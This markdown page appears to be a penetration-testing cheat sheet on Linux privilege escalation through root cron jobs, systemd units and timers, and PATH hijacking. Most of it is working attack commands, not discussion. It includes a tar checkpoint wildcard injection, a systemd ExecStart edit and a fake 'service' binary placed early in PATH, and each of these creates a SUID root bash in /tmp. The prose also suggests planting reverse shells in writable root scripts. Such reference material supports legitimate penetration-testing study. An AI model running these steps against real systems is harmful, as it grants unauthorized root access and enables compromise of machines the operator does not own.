---
title: Cron, services and PATH
description: Root cron jobs and wildcard injection, systemd units and timers, internal services, and PATH hijacking.
status: unverified
origin: privilege-escalation/linux-privesc.md §6, §8, §14
related:
  - linux-privilege-escalation/weak-permissions
  - linux-privilege-escalation/enumeration
---

## Cron jobs

```bash
cat /etc/crontab; ls -la /etc/cron.*; crontab -l; ls -la /var/spool/cron*
cat /etc/cron.d/*
grep -R "CRON" /var/log/syslog 2>/dev/null
./pspy64                               # catch cron running as root in real time
```
- Root cron calls a **writable script** → overwrite it with a reverse shell.
- Root cron uses a **relative path / wildcard / writable PATH** → inject.
- Wildcard injection (e.g. `tar * ` in a root cron in a writable dir):
```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > runme.sh
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh runme.sh"
```

## systemd services & timers

```bash
# Writable unit files executed as root
find /etc/systemd /lib/systemd /run/systemd -name "*.service" -writable 2>/dev/null
systemctl list-timers --all
# Edit a writable root service -> add:  ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb'
systemctl daemon-reload && systemctl restart <unit>
# A writable service referenced by a root timer = same win.
```

## Services / PATH / internal ports

```bash
ps aux | grep root
ss -tulpn; netstat -tulpn 2>/dev/null     # internal-only services to pivot into
cat /etc/passwd | grep -i service
# Service binary writable or PATH hijackable?
ls -la $(which SERVICE_BIN)
echo $PATH                                # writable dir early in PATH = hijack
```

## PATH hijacking (worked example)

```bash
# Root script/binary calls another binary by name (no absolute path) and you control an early PATH dir:
echo $PATH
cat > /tmp/evil/service <<'X'
#!/bin/bash
cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
X
chmod +x /tmp/evil/service
export PATH=/tmp/evil:$PATH     # when the root process runs `service`, yours fires
/tmp/rootbash -p
```
